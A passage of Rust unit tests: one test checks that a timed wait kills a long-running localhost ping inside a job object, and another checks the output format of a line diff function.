    let mut c = std::process::Command::new(crate::local_setup::system_tool("ping.exe"));
    c.args(["-n", "30", "127.0.0.1"]).stdin(std::process::Stdio::null()).stdout(std::process::Stdio::null()).stderr(std::process::Stdio::null());
    let mut child = job.spawn(&mut c).unwrap();
    let t = std::time::Instant::now();
    let r = wait_until(&mut child, t + Duration::from_secs(1));
    assert!(r.is_err() && t.elapsed() < Duration::from_secs(10), "{r:?} after {:?}", t.elapsed());
    assert!(child.try_wait().unwrap().is_some(), "killed");
    let mut quick = std::process::Command::new(crate::local_setup::system_tool("ping.exe"));
    quick.args(["-n", "1", "127.0.0.1"]).stdin(std::process::Stdio::null()).stdout(std::process::Stdio::null()).stderr(std::process::Stdio::null());
    let mut q = job.spawn(&mut quick).unwrap();
    assert!(wait_until(&mut q, std::time::Instant::now() + Duration::from_secs(30)).unwrap().success());
}

#[test]
fn diff_marks_kept_removed_and_added_lines() {
    assert_eq!(diff("a\nb\nc\n", "a\nx\nc\n"), ["  a", "+ x", "- b", "  c"]);
    assert_eq!(diff("", "a\n"), ["+ a"]);
}
